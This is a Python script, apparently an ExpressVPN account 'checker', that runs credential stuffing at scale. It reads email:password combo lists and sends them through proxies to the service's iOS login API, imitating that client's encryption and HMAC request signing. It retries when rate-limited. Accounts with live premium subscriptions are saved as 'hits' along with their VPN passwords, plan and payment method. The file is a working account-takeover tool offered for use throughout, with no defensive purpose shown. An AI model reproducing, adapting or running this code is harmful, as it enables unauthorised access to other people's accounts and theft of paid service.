import base64
import gzip
import hashlib
import hmac
import json
import os
import random
import string
from datetime import datetime
from io import BytesIO
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock

import requests
from Crypto.Cipher import AES, PKCS1_v1_5, DES3
from Crypto.PublicKey import RSA
from Crypto.Random import get_random_bytes
from asn1crypto import cms, x509, keys


class AesCryptographyService:

    def decrypt(self, data, key, iv):
        cipher = AES.new(key, AES.MODE_CBC, iv)
        decrypted = cipher.decrypt(data)
        padding_length = decrypted[-1]
        return decrypted[:-padding_length]


def get_byte_array(size):
    return get_random_bytes(size)


def envelope_encrypt(input_data, certificate):
    cert = x509.Certificate.load(certificate)
    issuer = cert.issuer
    serial_number = cert.serial_number
    public_key_info = cert.public_key

    if hasattr(public_key_info, 'parsed'):
        rsa_public_key = public_key_info.parsed
    else:
        rsa_public_key = keys.RSAPublicKey.load(public_key_info['public_key'].parsed.dump())

    modulus = rsa_public_key['modulus'].native
    public_exponent = rsa_public_key['public_exponent'].native
    rsa_key = RSA.construct((modulus, public_exponent))

    content_key = get_random_bytes(24)
    content_iv = get_random_bytes(8)

    pad_length = 8 - (len(input_data) % 8)
    if pad_length == 0:
        pad_length = 8
    padded_data = input_data + bytes([pad_length] * pad_length)

    cipher = DES3.new(content_key, DES3.MODE_CBC, content_iv)
    encrypted_content = cipher.encrypt(padded_data)

    cipher_rsa = PKCS1_v1_5.new(rsa_key)
    encrypted_key = cipher_rsa.encrypt(content_key)

    recipient_id = cms.IssuerAndSerialNumber({
        'issuer': issuer,
        'serial_number': serial_number
    })

    key_trans_recipient = cms.KeyTransRecipientInfo({
        'version': 0,
        'rid': cms.RecipientIdentifier(
            name='issuer_and_serial_number',
            value=recipient_id
        ),
        'key_encryption_algorithm': cms.KeyEncryptionAlgorithm({
            'algorithm': '1.2.840.113549.1.1.1',
        }),
        'encrypted_key': cms.OctetString(encrypted_key)
    })

    recipient_infos = cms.RecipientInfos([
        cms.RecipientInfo(
            name='ktri',
            value=key_trans_recipient
        )
    ])

    encrypted_content_info = cms.EncryptedContentInfo({
        'content_type': '1.2.840.113549.1.7.1',
        'content_encryption_algorithm': cms.EncryptionAlgorithm({
            'algorithm': '1.2.840.113549.3.7',
            'parameters': cms.OctetString(content_iv)
        }),
        'encrypted_content': encrypted_content
    })

    enveloped_data = cms.EnvelopedData({
        'version': 0,
        'recipient_infos': recipient_infos,
        'encrypted_content_info': encrypted_content_info
    })

    content_info = cms.ContentInfo({
        'content_type': '1.2.840.113549.1.7.3',
        'content': enveloped_data
    })

    return content_info.dump()


def gzip_data(input_string):
    input_bytes = input_string.encode('ascii')
    output_stream = BytesIO()
    with gzip.GzipFile(fileobj=output_stream, mode='wb') as gz:
        gz.write(input_bytes)
    return output_stream.getvalue()


def compute_signature(input_data, key):
    signature = hmac.new(key, input_data, hashlib.sha1).digest()
    return base64.b64encode(signature).decode('ascii')


def generate_random_string(length=64):
    return ''.join(random.choices(string.hexdigits.lower(), k=length))


def unix_time_to_date(unix_time):
    return datetime.fromtimestamp(int(unix_time)).strftime('%Y-%m-%d')


def save_hit(account_data):
    output_line = (
        f"{account_data['email']}:{account_data['password']} | "
        f"OVPNUsername = {account_data.get('ovpn_username', 'N/A')} | "
        f"OVPNPassword = {account_data.get('ovpn_password', 'N/A')} | "
        f"PPTPUsername = {account_data.get('pptp_username', 'N/A')} | "
        f"PPTPPassword = {account_data.get('pptp_password', 'N/A')} | "
        f"Plan = {account_data.get('plan', 'N/A')} | "
        f"ExpireDate = {account_data.get('expire_date', 'N/A')} | "
        f"DaysLeft = {account_data.get('days_left', 'N/A')} | "
        f"AutoRenew = {account_data.get('auto_renew', 'N/A')} | "
        f"PaymentMethod = {account_data.get('payment_method', 'N/A')} | "
        f"Script by @SkillIssueXD\n"
    )
    with open('ExpressVpnHits.txt', 'a', encoding='utf-8') as f:
        f.write(output_line)


def check_expressvpn(email, password, save_hits=True, proxy=None):
    account_data = {
        'email': email,
        'password': password,
        'is_premium': False
    }

    install_id = generate_random_string(64)
    base64_iv = base64.b64encode(get_byte_array(16)).decode('ascii')
    base64_key = base64.b64encode(get_byte_array(16)).decode('ascii')

    post_data = json.dumps({
        "email": email,
        "iv": base64_iv,
        "key": base64_key,
        "password": password
    })

    cert_base64 = "MIIDXTCCAkWgAwIBAgIJALPWYfHAoH+CMA0GCSqGSIb3DQEBCwUAMEUxCzAJBgNVBAYTAkFVMRMwEQYDVQQIDApTb21lLVN0YXRlMSEwHwYDVQQKDBhJbnRlcm5ldCBXaWRnaXRzIFB0eSBMdGQwHhcNMTcxMTA5MDUwNTIzWhcNMjcxMTA3MDUwNTIzWjBFMQswCQYDVQQGEwJBVTETMBEGA1UECAwKU29tZS1TdGF0ZTEhMB8GA1UECgwYSW50ZXJuZXQgV2lkZ2l0cyBQdHkgTHRkMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtUCqVSHRqQ5XnrnA4KEnGSLGRSHWgyOgpNzNjEUmjlO25Ojncaw0u+hHAns8I3kNPk0qFlGP7oLeZvFH8+duDF02j4yVFDHkHRGyTBe3PsYvztDVzmddtG8eBgwJ88PocBXDjJvCojfkyQ8sY4EtK3y0UDJj4uJKckVdLUL8wFt2DPj+A3E4/KgYELNXA3oUlNjFwr4kqpxeDjvTi3W4T02bhRXYXgDMgQgtLZMpf1zOpM2lfqRq6sFoOmzlBTv2qbvmcOSEz3ZamwFxoYDB86EfnKPCq6ZareO/1MWGHwxH24SoJhFmyOsvq/kPPa03GJnKtMUznTnBVhwWy7KJIwIDAQABo1AwTjAdBgNVHQ4EFgQUoKnoagA0CLOLTzDb2lQ/v/osUz0wHwYDVR0jBBgwFoAUoKnoagA0CLOLTzDb2lQ/v/osUz0wDAYDVR0TBAUwAwEB/zANBgkqhkiG9w0BAQsFAAOCAQEAmF8BLuzF0rY2T2v2jTpCiqKxXARjalSjmDJLzDTWojrurHC5C/xVB8Hg+8USHPoM4V7Hr0zE4GYT5N5V+pJp/CUHppzzY9uYAJ1iXJpLXQyRD/SR4BaacMHUqakMjRbm3hwyi/pe4oQmyg66rZClV6eBxEnFKofArNtdCZWGliRAy9P8krF8poSElJtvlYQ70vWiZVIU7kV6adMVFtmPq4stjog7c2Pu0EEylRlclWlD0r8YSuvA8XoMboYyfp+RiyixhqL1o2C1JJTjY4S/t+UvQq5xTsWun+PrDoEtupjto/0sRGnD9GB5Pe0J2+VGbx3ITPStNzOuxZ4BXLe7YA=="
    cert_bytes = base64.b64decode(cert_base64)

    gzipped_data = gzip_data(post_data)

    try:
        encrypted_post_data = envelope_encrypt(gzipped_data, cert_bytes)
    except Exception as e:
        return 'failed'

    hmac_key = "@~y{T4]wfJMA},qG}06rDO{f0<kYEwYWX'K)-GOyB^exg;K_k-J7j%$)L@[2me3~"
    header_raw = f"POST /apis/v2/credentials?client_version=11.5.2&installation_id={install_id}&os_name=ios&os_version=14.4"
    header_signature = compute_signature(header_raw.encode('ascii'), hmac_key.encode('ascii'))
    post_data_signature = compute_signature(encrypted_post_data, hmac_key.encode('ascii'))

    url = f"https://www.expressapisv2.net/apis/v2/credentials?client_version=11.5.2&installation_id={install_id}&os_name=ios&os_version=14.4"
    headers = {
        "User-Agent": "xvclient/v21.21.0 (ios; 14.4) ui/11.5.2",
        "Expect": "",
        "Content-Type": "application/octet-stream",
        "X-Body-Compression": "gzip",
        "X-Signature": f"2 {header_signature} 91c776e",
        "X-Body-Signature": f"2 {post_data_signature} 91c776e",
        "Accept-Language": "en",
        "Accept-Encoding": "gzip, deflate"
    }

    proxies = None
    if proxy:
        proxies = {
            'http': f'http://{proxy}',
            'https': f'http://{proxy}'
        }

    try:
        response = requests.post(url, data=encrypted_post_data, headers=headers, proxies=proxies, timeout=30)

        if response.status_code == 200:
            try:
                aes_service = AesCryptographyService()
                decrypted_response = aes_service.decrypt(
                    response.content,
                    base64.b64decode(base64_key),
                    base64.b64decode(base64_iv)
                )
                response_body = decrypted_response.decode('ascii')
            except Exception as e:
                return 'failed'

            try:
                response_json = json.loads(response_body)
                access_token = None

                if "access_token" in response_json:
                    access_token = response_json["access_token"]
                if "ovpn_username" in response_json:
                    account_data['ovpn_username'] = response_json['ovpn_username']
                if "ovpn_password" in response_json:
                    account_data['ovpn_password'] = response_json['ovpn_password']
                if "pptp_username" in response_json:
                    account_data['pptp_username'] = response_json['pptp_username']
                if "pptp_password" in response_json:
                    account_data['pptp_password'] = response_json['pptp_password']

                if access_token:
                    sub_raw = f"GET /apis/v2/subscription?access_token={access_token}&client_version=11.5.2&installation_id={install_id}&os_name=ios&os_version=14.4&reason=activation_with_email"
                    sub_header_signature = compute_signature(sub_raw.encode('ascii'), hmac_key.encode('ascii'))
                    batch_raw = f"POST /apis/v2/batch?client_version=11.5.2&installation_id={install_id}&os_name=ios&os_version=14.4"
                    batch_signature = compute_signature(batch_raw.encode('ascii'), hmac_key.encode('ascii'))

                    capture_body = json.dumps([{
                        "headers": {
                            "Accept-Language": "en",
                            "X-Signature": f"2 {sub_header_signature} 91c776e"
                        },
                        "method": "GET",
                        "url": f"/apis/v2/subscription?access_token={access_token}&client_version=11.5.2&installation_id={install_id}&os_name=ios&os_version=14.4&reason=activation_with_email"
                    }])

                    capture_body_signature = compute_signature(capture_body.encode('ascii'), hmac_key.encode('ascii'))
                    batch_url = f"https://www.expressapisv2.net/apis/v2/batch?client_version=11.5.2&installation_id={install_id}&os_name=ios&os_version=14.4"
                    batch_headers = {
                        "User-Agent": "xvclient/v21.21.0 (ios wiecz; 14.4) ui/11.5.2",
                        "X-Body-Compression": "gzip",
                        "X-Signature": f"2 {batch_signature} 91c776e",
                        "X-Body-Signature": f"2 {capture_body_signature} 91c776e",
                        "Accept-Language": "en",
                        "Accept-Encoding": "gzip, deflate",
                        "Content-Type": "application/json"
                    }

                    batch_response = requests.post(batch_url, data=capture_body, headers=batch_headers, proxies=proxies, timeout=30)

                    if batch_response.status_code == 429:
                        return 'rate_limited'

                    if batch_response.status_code == 200:
                        batch_data = batch_response.json()

                        if batch_data and len(batch_data) > 0:
                            item_status = batch_data[0].get('code') or batch_data[0].get('status')
                            if item_status == 429:
                                return 'rate_limited'

                        if batch_data and len(batch_data) > 0:
                            sub_data = batch_data[0].get('body', '{}')
                            if isinstance(sub_data, str):
                                sub_data = sub_data.replace('\\"', '"')
                                try:
                                    sub_json = json.loads(sub_data)

                                    if 'subscription' in sub_json:
                                        sub_json = sub_json['subscription']

                                    license_status = str(sub_json.get('license_status', '')).upper()

                                    if 'billing_cycle' in sub_json:
                                        account_data['plan'] = f"{sub_json['billing_cycle']} Month"
                                    if 'expiration_time' in sub_json:
                                        exp_time = sub_json['expiration_time']
                                        exp_date = unix_time_to_date(exp_time)
                                        account_data['expire_date'] = exp_date
                                        current_time = int(datetime.now().timestamp())
                                        days_left = int((int(exp_time) - current_time) / 86400)
                                        account_data['days_left'] = days_left
                                    if 'auto_bill' in sub_json:
                                        account_data['auto_renew'] = str(sub_json['auto_bill']).lower()
                                    if 'payment_method' in sub_json:
                                        account_data['payment_method'] = sub_json['payment_method']

                                    if license_status == 'REVOKED':
                                        return 'free'

                                    if license_status in ['ACTIVE', 'TRIAL', 'PAID']:
                                        if 'expiration_time' in sub_json:
                                            current_time = int(datetime.now().timestamp())
                                            exp_time = int(sub_json['expiration_time'])
                                            if exp_time > current_time:
                                                account_data['is_premium'] = True
                                                if save_hits:
                                                    save_hit(account_data)
                                                return 'premium'

                                    return 'failed'
                                except Exception as e:
                                    pass
            except Exception as e:
                pass

            return 'failed'

        elif response.status_code == 401:
            return 'failed'
        elif response.status_code == 429:
            return 'rate_limited'
        else:
            return 'failed'

    except Exception as e:
        return 'failed'


def load_residential_proxy(proxy_file):
    if not proxy_file or not os.path.exists(proxy_file):
        return None
    
    with open(proxy_file, 'r') as f:
        for line in f:
            line = line.strip()
            if line and '@' in line:
                return line
    return None


counter_lock = Lock()
display_lock = Lock()
stats = {
    'live': 0,
    'free_count': 0,
    'premium_count': 0,
    'failed_count': 0,
    'retry_count': 0
}


def update_display(total):
    import sys
    with display_lock:
        sys.stdout.write(
            f"\rLive {stats['live']}/{total} | "
            f"Free {stats['free_count']} | "
            f"Premium {stats['premium_count']} | "
            f"Failed {stats['failed_count']} | "
            f"Retry {stats['retry_count']}          "
        )
        sys.stdout.flush()


def process_combo(combo, total, proxy):
    if ':' not in combo:
        with counter_lock:
            stats['failed_count'] += 1
            stats['live'] += 1
        update_display(total)
        return

    email, password = combo.split(':', 1)
    result = check_expressvpn(email, password, proxy=proxy)

    max_attempts = 50
    attempts = 0
    while result == 'rate_limited' and attempts < max_attempts:
        attempts += 1
        with counter_lock:
            stats['retry_count'] += 1
        update_display(total)
        
        import time
        time.sleep(0.5)
        
        result = check_expressvpn(email, password, proxy=proxy)

    with counter_lock:
        stats['live'] += 1
        if result == 'premium':
            stats['premium_count'] += 1
        elif result == 'free':
            stats['free_count'] += 1
        else:
            stats['failed_count'] += 1

    update_display(total)


if __name__ == "__main__":
    import sys

    filename = input("Enter File Name: ").strip()

    if not os.path.exists(filename):
        print(f"Error: File '{filename}' not found!")
        exit(1)

    proxy_file = input("Enter Proxy File: ").strip()
    residential_proxy = load_residential_proxy(proxy_file) if proxy_file else None

    while True:
        try:
            workers_input = input("Enter Workers: ").strip()
            num_workers = int(workers_input)
            if num_workers > 0:
                break
            else:
                print("Please enter a positive number!")
        except ValueError:
            print("Please enter a valid number!")

    with open(filename, 'r') as f:
        combos = [line.strip() for line in f if line.strip()]

    total = len(combos)

    with ThreadPoolExecutor(max_workers=num_workers) as executor:
        futures = [executor.submit(process_combo, combo, total, residential_proxy) for combo in combos]
        
        for future in as_completed(futures):
            try:
                future.result()
            except Exception as e:
                pass

    print()
